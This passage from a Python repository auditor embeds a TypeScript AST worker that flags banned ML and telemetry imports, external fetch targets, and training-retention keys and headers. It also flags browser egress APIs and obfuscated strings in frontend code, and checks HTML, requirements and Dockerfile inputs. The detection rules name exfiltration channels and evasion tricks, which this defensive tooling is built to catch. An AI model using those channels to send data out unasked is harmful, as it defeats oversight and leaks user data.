      ts.isIdentifier(unwrap(node.expression.expression)) &&
      unwrap(node.expression.expression).text === 'String' &&
      node.arguments.length
    ) {
      const codes = [];
      for (const a of node.arguments) {
        const u = unwrap(a);
        if (ts.isNumericLiteral(u)) codes.push(Number(u.text));
        else return new Set();
      }
      return new Set([method === 'fromCodePoint' ? String.fromCodePoint(...codes) : String.fromCharCode(...codes)]);
    }
  }
  if (ts.isCallExpression(node)) {
    const callee = unwrap(node.expression);
    if (
      (ts.isIdentifier(callee) && callee.text === 'atob') ||
      (ts.isPropertyAccessExpression(callee) && callee.name.text === 'atob')
    ) {
      if (node.arguments.length) {
        const out = new Set();
        for (const s of resolveStrings(node.arguments[0], env, arrayEnv)) {
          try { out.add(Buffer.from(s, 'base64').toString('utf8')); } catch (_) {}
        }
        return cap(out);
      }
    }
  }
  return new Set();
}

function isTruthyStore(node, env, arrayEnv) {
  node = unwrap(node);
  if (!node) return true;
  if (
    node.kind === ts.SyntaxKind.FalseKeyword ||
    node.kind === ts.SyntaxKind.NullKeyword ||
    (ts.isIdentifier(node) && node.text === 'undefined') ||
    (ts.isNumericLiteral(node) && Number(node.text) === 0)
  ) {
    return false;
  }
  const strs = resolveStrings(node, env, arrayEnv);
  if (strs.size && Array.from(strs).every((s) => ['false', '0', 'no', 'off', ''].includes(s.trim().toLowerCase()))) {
    return false;
  }
  return true;
}

function lineOf(sf, node) {
  return sf.getLineAndCharacterOfPosition(node.getStart(sf)).line + 1;
}

function checkPackage(spec, relpath, line, findings) {
  const trimmed = spec.trim();
  const low = trimmed.toLowerCase();
  for (const banned of BANNED_JS_PACKAGES) {
    if (low === banned || low.startsWith(banned + '/')) {
      findings.push(`${relpath}:${line}: banned ML/telemetry/LLM frontend import \`${spec}\``);
    }
  }
  if (EXTERNAL_URL_RE.test(trimmed) || PROTO_REL_URL_RE.test(trimmed)) {
    findings.push(`${relpath}:${line}: external module specifier \`${spec}\``);
  }
  if (!trimmed.startsWith('./') && !trimmed.startsWith('../')) {
    const allowed = Array.from(ALLOWED_WEB_IMPORTS).some((p) => trimmed === p || trimmed.startsWith(p + '/'));
    if (!allowed) {
      findings.push(`${relpath}:${line}: unallowlisted frontend module import \`${spec}\``);
    }
  }
}

function checkKv(key, valNode, env, arrayEnv, relpath, line, findings) {
  const kLow = key.trim().toLowerCase();
  if (kLow === 'store' && isTruthyStore(valNode, env, arrayEnv)) {
    findings.push(`${relpath}:${line}: opt-in provider storage flag \`store\` in frontend code`);
  } else if (BANNED_TRAINING_KEYS.has(kLow)) {
    findings.push(`${relpath}:${line}: banned training/retention key \`${key}\` in frontend code`);
  } else if (BANNED_TRAINING_HEADERS.has(kLow)) {
    findings.push(`${relpath}:${line}: banned training/retention header \`${key}\` in frontend code`);
  } else if (kLow === 'purpose') {
    for (const pv of resolveStrings(valNode, env, arrayEnv)) {
      if (BANNED_PURPOSE_VALUES.has(pv.trim().toLowerCase())) {
        findings.push(`${relpath}:${line}: fine-tuning/batch upload \`purpose: ${pv}\` in frontend code`);
      }
    }
  }
}

function checkJsonValue(obj, relpath, line, findings) {
  if (Array.isArray(obj)) {
    for (const item of obj) checkJsonValue(item, relpath, line, findings);
    return;
  }
  if (!obj || typeof obj !== 'object') return;
  for (const [k, v] of Object.entries(obj)) {
    const kLow = k.trim().toLowerCase();
    if (kLow === 'store' && ![false, null, 0, 'false', '0', 'no', 'off', ''].includes(v)) {
      findings.push(`${relpath}:${line}: opt-in provider storage flag \`store\` in JSON.parse payload`);
    } else if (BANNED_TRAINING_KEYS.has(kLow)) {
      findings.push(`${relpath}:${line}: banned training/retention key \`${k}\` in JSON.parse payload`);
    } else if (BANNED_TRAINING_HEADERS.has(kLow)) {
      findings.push(`${relpath}:${line}: banned training/retention header \`${k}\` in JSON.parse payload`);
    } else if (kLow === 'purpose' && typeof v === 'string' && BANNED_PURPOSE_VALUES.has(v.trim().toLowerCase())) {
      findings.push(`${relpath}:${line}: fine-tuning/batch upload \`purpose: ${v}\` in JSON.parse payload`);
    }
    checkJsonValue(v, relpath, line, findings);
  }
}

function checkPairArray(argNode, env, arrayEnv, relpath, line, findings) {
  const arr = unwrap(argNode);
  if (!arr || !ts.isArrayLiteralExpression(arr)) return;
  for (const el of arr.elements) {
    const pair = unwrap(el);
    if (pair && ts.isArrayLiteralExpression(pair) && pair.elements.length >= 2) {
      for (const k of resolveStrings(pair.elements[0], env, arrayEnv)) {
        checkKv(k, pair.elements[1], env, arrayEnv, relpath, line, findings);
      }
    }
  }
}

function scanSource(source, relpath) {
  const isJsx = /\.(?:tsx|jsx)$/i.test(relpath);
  const kind = isJsx ? ts.ScriptKind.TSX : ts.ScriptKind.TS;
  const sf = ts.createSourceFile(relpath, source, ts.ScriptTarget.Latest, true, kind);
  const findings = [];

  if (sf.parseDiagnostics && sf.parseDiagnostics.length) {
    for (const d of sf.parseDiagnostics) {
      const line = d.start != null ? sf.getLineAndCharacterOfPosition(d.start).line + 1 : 1;
      const msg = ts.flattenDiagnosticMessageText(d.messageText, ' ');
      findings.push(`${relpath}:${line}: TS/JS parse error fails closed (${msg})`);
    }
  }

  // Pass 1: multi-value string + string-array environment
  const env = new Map();
  const arrayEnv = new Map();
  function addEnv(name, vals) {
    if (!vals.size) return false;
    let b = env.get(name);
    if (!b) { b = new Set(); env.set(name, b); }
    const before = b.size;
    for (const v of vals) b.add(v);
    if (b.size > 32) env.set(name, cap(b));
    return env.get(name).size !== before;
  }
  function recordArray(name, initNode) {
    const u = unwrap(initNode);
    if (u && ts.isArrayLiteralExpression(u)) {
      const elemSets = u.elements.map((e) => Array.from(resolveStrings(e, env, arrayEnv)));
      if (elemSets.length && elemSets.every((s) => s.length)) {
        arrayEnv.set(name, elemSets);
      }
    }
  }
  for (let pass = 0; pass < 3; pass++) {
    let changed = false;
    (function walkEnv(n) {
      if (ts.isVariableDeclaration(n) && ts.isIdentifier(n.name) && n.initializer) {
        recordArray(n.name.text, n.initializer);
        changed = addEnv(n.name.text, resolveStrings(n.initializer, env, arrayEnv)) || changed;
      } else if (ts.isBinaryExpression(n) && ts.isIdentifier(n.left)) {
        if (n.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
          recordArray(n.left.text, n.right);
          changed = addEnv(n.left.text, resolveStrings(n.right, env, arrayEnv)) || changed;
        } else if (n.operatorToken.kind === ts.SyntaxKind.PlusEqualsToken) {
          const rhs = resolveStrings(n.right, env, arrayEnv);
          if (rhs.size) {
            const prev = env.get(n.left.text) || new Set();
            const comb = new Set(rhs);
            for (const p of prev) for (const r of rhs) comb.add(p + r);
            changed = addEnv(n.left.text, cap(comb)) || changed;
          }
        }
      }
      ts.forEachChild(n, walkEnv);
    })(sf);
    if (!changed) break;
  }

  // Pass 2: AST audit
  (function walk(node) {
    // Imports & re-exports
    if (ts.isImportDeclaration(node) && node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
      checkPackage(node.moduleSpecifier.text, relpath, lineOf(sf, node), findings);
    }
    if (ts.isExportDeclaration(node) && node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
      checkPackage(node.moduleSpecifier.text, relpath, lineOf(sf, node), findings);
    }
    if (ts.isImportEqualsDeclaration(node) && ts.isExternalModuleReference(node.moduleReference)) {
      for (const s of resolveStrings(node.moduleReference.expression, env, arrayEnv)) {
        checkPackage(s, relpath, lineOf(sf, node), findings);
      }
    }

    // Variable destructuring / aliasing of global/sensitive objects (`const { parse } = JSON`, `const w = window`)
    if (ts.isVariableDeclaration(node) && node.initializer) {
      const init = unwrap(node.initializer);
      if (ts.isIdentifier(init) && BANNED_ELEMENT_ACCESS_OBJECTS.has(init.text)) {
        if (ts.isObjectBindingPattern(node.name)) {
          findings.push(`${relpath}:${lineOf(sf, node)}: destructuring \`${init.text}\` fails closed`);
        } else {
          findings.push(`${relpath}:${lineOf(sf, node)}: aliasing \`${init.text}\` fails closed`);
        }
      }
    }

    // JSX `<script>`, `<iframe>`, `<img>` elements
    if (ts.isJsxOpeningElement(node) || ts.isJsxSelfClosingElement(node)) {
      if (ts.isIdentifier(node.tagName) && BANNED_JSX_TAGS.has(node.tagName.text.toLowerCase())) {
        findings.push(`${relpath}:${lineOf(sf, node)}: JSX \`<${node.tagName.text}>\` element forbidden in browser code`);
      }
    }

    // Calls: import(), require(), fetch(), headers.set/append()
    if (ts.isCallExpression(node)) {
      const expr = unwrap(node.expression);
      const line = lineOf(sf, node);
      if (expr.kind === ts.SyntaxKind.ImportKeyword || (ts.isIdentifier(expr) && expr.text === 'require')) {
        const specs = node.arguments.length ? resolveStrings(node.arguments[0], env, arrayEnv) : new Set();
        if (!specs.size) {
          findings.push(`${relpath}:${line}: unresolvable dynamic import/require fails closed`);
        }
        for (const s of specs) checkPackage(s, relpath, line, findings);
      }
      if (ts.isIdentifier(expr) && expr.text === 'fetch' && node.arguments.length) {
        for (const u of resolveStrings(node.arguments[0], env, arrayEnv)) {
          if (EXTERNAL_URL_RE.test(u) || PROTO_REL_URL_RE.test(u)) {
            findings.push(`${relpath}:${line}: unallowlisted external fetch target \`${u.slice(0, 120)}\``);
          }
        }
      }
      if (ts.isPropertyAccessExpression(expr) && (expr.name.text === 'set' || expr.name.text === 'append') && node.arguments.length >= 2) {
        for (const k of resolveStrings(node.arguments[0], env, arrayEnv)) {
          checkKv(k, node.arguments[1], env, arrayEnv, relpath, line, findings);
        }
      }
      if (
        ts.isPropertyAccessExpression(expr) &&
        ts.isIdentifier(unwrap(expr.expression)) &&
        unwrap(expr.expression).text === 'JSON' &&
        expr.name.text === 'parse' &&
        node.arguments.length
      ) {
        for (const raw of resolveStrings(node.arguments[0], env, arrayEnv)) {
          try { checkJsonValue(JSON.parse(raw), relpath, line, findings); } catch (_) {}
        }
      }
      if (
        ts.isPropertyAccessExpression(expr) &&
        ts.isIdentifier(unwrap(expr.expression)) &&
        unwrap(expr.expression).text === 'Object' &&
        expr.name.text === 'fromEntries' &&
        node.arguments.length
      ) {
        checkPairArray(node.arguments[0], env, arrayEnv, relpath, line, findings);
      }
      if (
        ts.isPropertyAccessExpression(expr) &&
        ts.isIdentifier(unwrap(expr.expression)) &&
        unwrap(expr.expression).text === 'Reflect' &&
        expr.name.text === 'get' &&
        node.arguments.length >= 2
      ) {
        for (const k of resolveStrings(node.arguments[1], env, arrayEnv)) {
          if (BANNED_TRANSPORTS.has(k) || k === 'Image') {
            findings.push(`${relpath}:${line}: Reflect.get lookup of unallowlisted browser egress API \`${k}\``);
          }
        }
      }
    }

    // `new Image()`, `new Request()`, `new WebSocket()`, `new XMLHttpRequest()`, `new EventSource()`, `new Map(...)`, `new Headers(...)`
    if (ts.isNewExpression(node)) {
      const expr = unwrap(node.expression);
      const name = ts.isIdentifier(expr) ? expr.text : (ts.isPropertyAccessExpression(expr) ? expr.name.text : '');
      if (name === 'Image' || name === 'Request' || BANNED_TRANSPORTS.has(name)) {
        findings.push(`${relpath}:${lineOf(sf, node)}: unallowlisted browser egress constructor \`new ${name}()\``);
      }
      if ((name === 'Map' || name === 'Headers') && node.arguments && node.arguments.length) {
        checkPairArray(node.arguments[0], env, arrayEnv, relpath, lineOf(sf, node), findings);
      }
    }

    // Identifier / PropertyAccess / ElementAccess for banned browser transports, dynamic deserializers & bare globals
    if (ts.isIdentifier(node) && BANNED_TRANSPORTS.has(node.text)) {
      findings.push(`${relpath}:${lineOf(sf, node)}: unallowlisted browser egress/exec API \`${node.text}\``);
    }
    if (ts.isIdentifier(node) && BANNED_BARE_GLOBALS.has(node.text)) {
      const p = node.parent;
      const isDirectPropBase = p && ts.isPropertyAccessExpression(p) && p.expression === node;
      const isNonValuePos = p && (
        (ts.isPropertyAccessExpression(p) && p.name === node) ||
        (ts.isPropertyAssignment(p) && p.name === node) ||
        (ts.isPropertySignature(p) && p.name === node) ||
        ts.isTypeReferenceNode(p) ||
        (ts.isParameter(p) && p.name === node) ||
        (ts.isVariableDeclaration(p) && p.name === node)
      );
      const isDocFallback = node.text === 'document' && p && ts.isBinaryExpression(p) &&
        p.operatorToken.kind === ts.SyntaxKind.QuestionQuestionToken && p.right === node;
      if (!isDirectPropBase && !isNonValuePos && !isDocFallback) {
        findings.push(`${relpath}:${lineOf(sf, node)}: bare global reference \`${node.text}\` fails closed`);
      }
    }
    if (ts.isPropertyAccessExpression(node)) {
      const recv = unwrap(node.expression);
      const prop = node.name.text;
      if (ts.isIdentifier(recv)) {
        if (recv.text === 'JSON' && prop === 'parse') {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`JSON.parse\` reference forbidden in browser code`);
        } else if (recv.text === 'Object' && prop === 'fromEntries') {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`Object.fromEntries\` reference forbidden in browser code`);
        } else if (recv.text === 'Reflect') {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`Reflect.${prop}\` reflection forbidden in browser code`);
        } else if (recv.text === 'document' && prop === 'write') {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`document.write\` forbidden in browser code`);
        } else if (recv.text === 'window' && prop === 'open') {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`window.open\` forbidden in browser code`);
        } else if (recv.text === 'location' && (prop === 'assign' || prop === 'replace')) {
          findings.push(`${relpath}:${lineOf(sf, node)}: \`location.${prop}\` navigation forbidden in browser code`);
        }
      }
      if (ts.isPropertyAccessExpression(recv) && recv.name.text === 'location' && (prop === 'assign' || prop === 'replace')) {
        findings.push(`${relpath}:${lineOf(sf, node)}: \`location.${prop}\` navigation forbidden in browser code`);
      }
    }
    if (ts.isElementAccessExpression(node) && node.argumentExpression) {
      const recv = unwrap(node.expression);
      if (ts.isIdentifier(recv) && BANNED_ELEMENT_ACCESS_OBJECTS.has(recv.text)) {
        findings.push(`${relpath}:${lineOf(sf, node)}: dynamic bracket access on \`${recv.text}\` fails closed`);
      }
      for (const k of resolveStrings(node.argumentExpression, env, arrayEnv)) {
        if (BANNED_TRANSPORTS.has(k) || k === 'Image' || k === 'parse' || k === 'fromEntries') {
          findings.push(`${relpath}:${lineOf(sf, node)}: bracket lookup of unallowlisted browser API \`${k}\``);
        }
      }
    }

    // Object literal properties (handles multiline `store:\n true`) & shorthand properties
    if (ts.isPropertyAssignment(node)) {
      const line = lineOf(sf, node);
      let keys = new Set();
      if (ts.isIdentifier(node.name) || ts.isStringLiteral(node.name) || ts.isNumericLiteral(node.name)) {
        keys.add(node.name.text);
      } else if (ts.isComputedPropertyName(node.name)) {
        keys = resolveStrings(node.name.expression, env, arrayEnv);
      }
      for (const k of keys) checkKv(k, node.initializer, env, arrayEnv, relpath, line, findings);
    }
    if (ts.isShorthandPropertyAssignment(node)) {
      checkKv(node.name.text, node.name, env, arrayEnv, relpath, lineOf(sf, node), findings);
    }

    // Assignments: `body.store = true`, `headers['X-OpenAI-Data-Sharing'] = 'true'`, `el.src = '//...'`, `location.href = ...`
    if (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.EqualsToken) {
      const line = lineOf(sf, node);
      const lhs = unwrap(node.left);
      const rhs = unwrap(node.right);
      if (ts.isIdentifier(rhs) && BANNED_ELEMENT_ACCESS_OBJECTS.has(rhs.text)) {
        findings.push(`${relpath}:${line}: aliasing \`${rhs.text}\` fails closed`);
      }
      if (ts.isIdentifier(lhs) && lhs.text === 'location') {
        findings.push(`${relpath}:${line}: write to \`location\` forbidden in browser code`);
      }
      if (ts.isPropertyAccessExpression(lhs)) {
        const prop = lhs.name.text;
        const recv = unwrap(lhs.expression);
        if (
          prop === 'href' && (
            (ts.isIdentifier(recv) && recv.text === 'location') ||
            (ts.isPropertyAccessExpression(recv) && recv.name.text === 'location')
          )
        ) {
          findings.push(`${relpath}:${line}: write to \`location.href\` forbidden in browser code`);
        }
        checkKv(prop, node.right, env, arrayEnv, relpath, line, findings);
        if (prop === 'src' || prop === 'href' || prop === 'action') {
          for (const u of resolveStrings(node.right, env, arrayEnv)) {
            if (EXTERNAL_URL_RE.test(u) || PROTO_REL_URL_RE.test(u)) {
              findings.push(`${relpath}:${line}: external URL assigned to \`.${prop}\``);
            }
          }
        }
      } else if (ts.isElementAccessExpression(lhs) && lhs.argumentExpression) {
        for (const k of resolveStrings(lhs.argumentExpression, env, arrayEnv)) {
          checkKv(k, node.right, env, arrayEnv, relpath, line, findings);
        }
      }
    }

    // Every resolved string / template / concat expression
    if (
      ts.isStringLiteral(node) ||
      ts.isNoSubstitutionTemplateLiteral(node) ||
      ts.isTemplateExpression(node) ||
      (ts.isBinaryExpression(node) && node.operatorToken.kind === ts.SyntaxKind.PlusToken) ||
      (ts.isCallExpression(node) && (
        (ts.isPropertyAccessExpression(node.expression) &&
          ['concat', 'join', 'replace', 'fromCharCode', 'fromCodePoint', 'atob'].includes(node.expression.name.text)) ||
        (ts.isIdentifier(unwrap(node.expression)) && unwrap(node.expression).text === 'atob')
      ))
    ) {
      const line = lineOf(sf, node);
      for (const resolved of resolveStrings(node, env, arrayEnv)) {
        if (!resolved) continue;
        const low = resolved.toLowerCase();
        for (const [label, pat] of BANNED_ENDPOINT_RES) {
          if (pat.test(resolved)) {
            findings.push(`${relpath}:${line}: ${label} in frontend code`);
          }
        }
        for (const host of BANNED_JS_HOSTS) {
          if (low.includes(host)) {
            findings.push(`${relpath}:${line}: direct provider/telemetry host \`${host}\` in frontend code`);
          }
        }
        if (EXTERNAL_URL_RE.test(resolved)) {
          findings.push(`${relpath}:${line}: unallowlisted external URL in browser code`);
        }
        if (PROTO_REL_URL_RE.test(resolved)) {
          findings.push(`${relpath}:${line}: unallowlisted protocol-relative URL in browser code`);
        }
        if (BANNED_TRAINING_HEADERS.has(low.trim())) {
          findings.push(`${relpath}:${line}: banned training/retention header \`${resolved}\` in frontend code`);
        }
      }
    }

    ts.forEachChild(node, walk);
  })(sf);

  return Array.from(new Set(findings)).sort();
}

const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on('line', (line) => {
  if (!line.trim()) return;
  try {
    const req = JSON.parse(line);
    const out = scanSource(req.source, req.relpath);
    process.stdout.write(JSON.stringify({ ok: true, findings: out }) + '\n');
  } catch (err) {
    process.stdout.write(JSON.stringify({ ok: false, error: String(err) }) + '\n');
  }
});
"""

_TS_PROC: subprocess.Popen | None = None


def _shutdown_ts_worker() -> None:
    global _TS_PROC
    proc = _TS_PROC
    _TS_PROC = None
    if proc is None:
        return
    try:
        if proc.stdin and not proc.stdin.closed:
            proc.stdin.close()
    except OSError:
        pass
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.terminate()
        try:
            proc.wait(timeout=2)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait(timeout=2)
    for stream in (proc.stdout, proc.stderr):
        try:
            if stream and not stream.closed:
                stream.close()
        except OSError:
            pass


atexit.register(_shutdown_ts_worker)


def _get_ts_worker() -> subprocess.Popen:
    global _TS_PROC
    if _TS_PROC is not None and _TS_PROC.poll() is None:
        return _TS_PROC
    _shutdown_ts_worker()
    node = shutil.which("node")
    ts_dir = REPO / "web" / "node_modules" / "typescript"
    if not node or not ts_dir.is_dir():
        raise RuntimeError(
            "TypeScript AST audit requires `node` on PATH and `web/node_modules/typescript` "
            "(failing closed rather than falling back to regex parsing)"
        )
    _TS_PROC = subprocess.Popen(
        [
            node,
            "-e",
            _TS_WORKER_JS,
            str(ts_dir),
            json.dumps(sorted(BANNED_JS_PACKAGES)),
            json.dumps(list(BANNED_JS_HOSTS)),
            json.dumps(sorted(BANNED_TRAINING_KEYS)),
            json.dumps(sorted(BANNED_TRAINING_HEADERS)),
            json.dumps(sorted(BANNED_PURPOSE_VALUES)),
            json.dumps(sorted(ALLOWED_WEB_IMPORTS)),
        ],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        bufsize=1,
    )
    return _TS_PROC


def scan_js_source(source: str, relpath: str) -> list[str]:
    """Scan one TS/TSX/JS/JSX/MJS/CJS file using the real TypeScript compiler AST."""
    proc = _get_ts_worker()
    assert proc.stdin is not None and proc.stdout is not None
    proc.stdin.write(json.dumps({"source": source, "relpath": relpath}) + "\n")
    proc.stdin.flush()
    resp_line = proc.stdout.readline()
    if not resp_line:
        err = proc.stderr.read() if proc.stderr else ""
        _shutdown_ts_worker()
        return [f"{relpath}: TypeScript AST worker terminated unexpectedly ({err.strip()[:200]})"]
    resp = json.loads(resp_line)
    if not resp.get("ok"):
        return [f"{relpath}: TypeScript AST worker error ({resp.get('error')})"]
    return list(resp["findings"])


ALLOWED_INDEX_HTML_TAGS: dict[str, frozenset[str]] = {
    "html": frozenset({"lang"}),
    "head": frozenset(),
    "meta": frozenset({"charset", "name", "content"}),
    "title": frozenset(),
    "body": frozenset(),
    "header": frozenset({"id"}),
    "div": frozenset({"id", "class", "role", "aria-label"}),
    "main": frozenset(),
    "h1": frozenset(),
    "p": frozenset(),
    "strong": frozenset(),
    "a": frozenset({"href"}),
    "small": frozenset(),
    "span": frozenset({"data-standing-help-status", "role", "aria-live"}),
    "script": frozenset({"type", "src"}),
}
_HTML_UNSAFE_VALUE_RE = re.compile(
    r"(?:://|^\s*//|\b(?:data|javascript|blob):|\\[0-9a-fA-F]{1,6})",
    re.IGNORECASE,
)


class _IndexHtmlAuditor(html.parser.HTMLParser):
    """Closed positive tag & attribute allowlist for `web/index.html`."""

    def __init__(self, relpath: str):
        super().__init__(convert_charrefs=True)
        self.relpath = relpath
        self.findings: list[str] = []
        self._in_script = False
        self._script_line = 0
        self._script_chunks: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        tag_low = tag.lower()
        line, _ = self.getpos()
        allowed_attrs = ALLOWED_INDEX_HTML_TAGS.get(tag_low)
        if allowed_attrs is None:
            self.findings.append(
                f"{self.relpath}:{line}: unallowlisted HTML tag `<{tag_low}>` fails closed")
        for name, val in attrs:
            name_low = name.lower()
            v = (val or "").strip()
            v_low = v.lower()
            if allowed_attrs is not None and name_low not in allowed_attrs:
                self.findings.append(
                    f"{self.relpath}:{line}: unallowlisted attribute `{name_low}` on `<{tag_low}>` fails closed")
            if tag_low == "iframe" and name_low == "srcdoc" and v:
                self.findings.extend(scan_index_html(v, f"{self.relpath}:iframe-srcdoc:{line}"))
            for host in BANNED_JS_HOSTS:
                if host in v_low:
                    self.findings.append(
                        f"{self.relpath}:{line}: banned provider/telemetry host `{host}` in `<{tag_low} {name_low}=...>`")
            if _HTML_UNSAFE_VALUE_RE.search(v):
                self.findings.append(
                    f"{self.relpath}:{line}: external/unsafe URL or escape in `<{tag_low} {name_low}=...>`")
            if tag_low == "script" and name_low == "src":
                if not v.startswith("/src/") or ".." in v or "://" in v or v.startswith("//"):
                    self.findings.append(
                        f"{self.relpath}:{line}: `<script src=...>` must stay inside `/src/` (got `{v[:120]}`)")
            if tag_low == "script" and name_low == "type" and v != "module":
                self.findings.append(
                    f"{self.relpath}:{line}: `<script type=...>` must be `module` (got `{v[:60]}`)")
            if tag_low == "a" and name_low == "href":
                if not (v_low.startswith("tel:") or (v.startswith("/") and not v.startswith("//"))):
                    self.findings.append(
                        f"{self.relpath}:{line}: `<a href=...>` must be `tel:` or same-origin `/...` (got `{v[:120]}`)")
            if tag_low == "meta" and name_low == "charset" and v_low != "utf-8":
                self.findings.append(
                    f"{self.relpath}:{line}: `<meta charset=...>` must be `utf-8` (got `{v[:40]}`)")
            if tag_low == "meta" and name_low == "name" and v_low != "viewport":
                self.findings.append(
                    f"{self.relpath}:{line}: unallowlisted `<meta name={v!r}>` fails closed")
            if tag_low == "meta" and name_low == "content":
                if re.search(r"url\s*=", v, re.IGNORECASE):
                    self.findings.append(
                        f"{self.relpath}:{line}: `<meta content=...>` URL redirect forbidden")
        if tag_low == "script":
            self._in_script = True
            self._script_line = line
            self._script_chunks = []

    def handle_data(self, data: str) -> None:
        if self._in_script:
            self._script_chunks.append(data)

    def handle_endtag(self, tag: str) -> None:
        tag_low = tag.lower()
        if tag_low == "script" and self._in_script:
            body = "".join(self._script_chunks)
            self._in_script = False
            self._script_chunks = []
            if body.strip():
                self.findings.append(
                    f"{self.relpath}:{self._script_line}: inline `<script>` body forbidden in `web/index.html`")
                self.findings.extend(scan_js_source(body, f"{self.relpath}:inline-script:{self._script_line}"))

    def finalize(self) -> None:
        if self._in_script:
            self.findings.append(
                f"{self.relpath}:{self._script_line}: unclosed `<script>` tag fails closed")


def scan_index_html(html_text: str, relpath: str = "web/index.html") -> list[str]:
    """Scan `web/index.html` against a closed positive tag/attribute allowlist
    via `html.parser.HTMLParser` (entity-decoding, attribute-aware)."""
    auditor = _IndexHtmlAuditor(relpath)
    auditor.feed(html_text)
    auditor.close()
    auditor.finalize()
    return sorted(set(auditor.findings))


# ── Invariant C: Dependency & lockfile scanners ──────────────────────────────

def _norm_py_dep(spec: str) -> str:
    m = re.match(r"^\s*([A-Za-z0-9_.\-]+)", spec)
    if not m:
        return ""
    return re.sub(r"[-_.]+", "_", m.group(1)).lower()


def _is_banned_py_dep(norm: str) -> bool:
    if not norm:
        return False
    if norm in BANNED_PY_DEPS:
        return True
    return any(norm.startswith(pref) for pref in BANNED_PY_DEP_PREFIXES)


def scan_pyproject_toml(text: str, label: str = "packages/spine/pyproject.toml") -> list[str]:
    findings: list[str] = []
    data = tomllib.loads(text)
    project = data.get("project", {})
    dynamic = [str(d).lower() for d in (project.get("dynamic") or [])]
    for dyn_field in ("dependencies", "optional-dependencies"):
        if dyn_field in dynamic:
            findings.append(f"{label} [project.dynamic]: dynamic `{dyn_field}` fails closed")
    st_dyn = ((data.get("tool") or {}).get("setuptools") or {}).get("dynamic") or {}
    for dyn_field in ("dependencies", "optional-dependencies"):
        if dyn_field in st_dyn:
            findings.append(f"{label} [tool.setuptools.dynamic]: dynamic `{dyn_field}` fails closed")
    all_specs: list[tuple[str, str]] = []
    for dep in project.get("dependencies", []):
        if isinstance(dep, str):
            all_specs.append(("dependencies", dep))
    for group, deps in (project.get("optional-dependencies") or {}).items():
        for dep in deps:
            if isinstance(dep, str):
                all_specs.append((f"optional-dependencies.{group}", dep))
    for group, deps in (data.get("dependency-groups") or {}).items():
        if isinstance(deps, list):
            for dep in deps:
                if isinstance(dep, str):
                    all_specs.append((f"dependency-groups.{group}", dep))
    for dep in (data.get("build-system") or {}).get("requires", []):
        if isinstance(dep, str):
            all_specs.append(("build-system.requires", dep))
    for section, spec in all_specs:
        norm = _norm_py_dep(spec)
        if _is_banned_py_dep(norm):
            findings.append(f"{label} [{section}]: banned ML/training/telemetry dependency `{spec}`")
        if re.search(r"(?:git\+|https?://|file://|\bfile:)", spec, re.IGNORECASE):
            findings.append(f"{label} [{section}]: unpinned URL/VCS/file dependency `{spec}` fails closed")
    return sorted(set(findings))


_CODING_COOKIE_RE = re.compile(r"coding[:=]\s*([-\w.]+)", re.IGNORECASE)
_REQ_FORBIDDEN_OPT_RE = re.compile(
    r"(?:^|\s)(?:-[rceif](?!-)|--(?:requirement|constraint|editable|index-url|extra-index-url|find-links|trusted-host)\b)",
    re.IGNORECASE,
)


def scan_requirements_txt(text: str, label: str = "road/requirements.txt") -> list[str]:
    findings: list[str] = []
    # Reject PEP-263 non-UTF-8 coding cookies (`# coding: utf-7` etc.)
    for lineno, raw in enumerate(text.splitlines()[:2], 1):
        m = _CODING_COOKIE_RE.search(raw)
        if m and m.group(1).lower().replace("_", "-") not in ("utf-8", "utf8", "ascii"):
            findings.append(f"{label}:{lineno}: non-UTF-8 encoding cookie `{m.group(1)}` fails closed")

    # Join backslash line continuations (catches `tor\\\nch==2.5.0` while preserving hash lists)
    joined = re.sub(r"\\\r?\n", "", text)
    for lineno, raw in enumerate(joined.splitlines(), 1):
        # Strip inline `# comment`
        line = re.sub(r"(?:^|\s)#.*$", "", raw).strip()
        if not line:
            continue
        if _REQ_FORBIDDEN_OPT_RE.search(line):
            findings.append(f"{label}:{lineno}: unverified pip requirement/index option `{line[:120]}` fails closed")
            continue
        if line.startswith("--"):
            continue
        # Strip valid `--hash=sha256:...` tokens before checking URLs/local paths
        without_hashes = re.sub(r"--hash=sha(?:256|384|512):[0-9a-fA-F]+", "", line).strip()
        if re.search(r"(?:git\+|hg\+|svn\+|bzr\+|https?://|file://|ssh://|ftp://|s3://|\.(?:whl|tar\.gz|zip)\b|(?:^|\s)\.{0,2}/)", without_hashes, re.IGNORECASE):
            findings.append(f"{label}:{lineno}: unpinned URL/VCS/local-wheel requirement `{without_hashes[:120]}` fails closed")
            continue
        norm = _norm_py_dep(without_hashes)
        if _is_banned_py_dep(norm):
            findings.append(f"{label}:{lineno}: banned ML/training/telemetry locked dependency `{norm}`")
    return sorted(set(findings))


def _dockerfile_instructions(text: str) -> list[str]:
    """Parse Dockerfile logical instructions, joining `\\` continuations and
    stripping `# comment` lines inside continuations (matching BuildKit/Docker)."""
    instructions: list[str] = []
    buf: list[str] = []
    for raw in text.splitlines():
        stripped = raw.strip()
        if not stripped or stripped.startswith("#"):
            continue
        if stripped.endswith("\\"):
            buf.append(stripped[:-1])
        else:
            buf.append(stripped)
            instructions.append(" ".join(buf))
            buf = []
    if buf:
        instructions.append(" ".join(buf))
    return instructions


ALLOWED_DOCKERFILE_INSTRUCTIONS: frozenset[str] = frozenset({
    "FROM", "WORKDIR", "COPY", "RUN", "ENV", "USER", "EXPOSE", "CMD",
})
ALLOWED_DOCKERFILE_ENV_KEYS: frozenset[str] = frozenset({
    "PYTHONUNBUFFERED", "PYTHONDONTWRITEBYTECODE",
})
ALLOWED_DOCKERFILE_PIP_DEPS: frozenset[str] = frozenset({
    "psycopg", "fastapi", "uvicorn", "procrastinate",
})
ALLOWED_DOCKERFILE_FROM_IMAGES: frozenset[str] = frozenset({
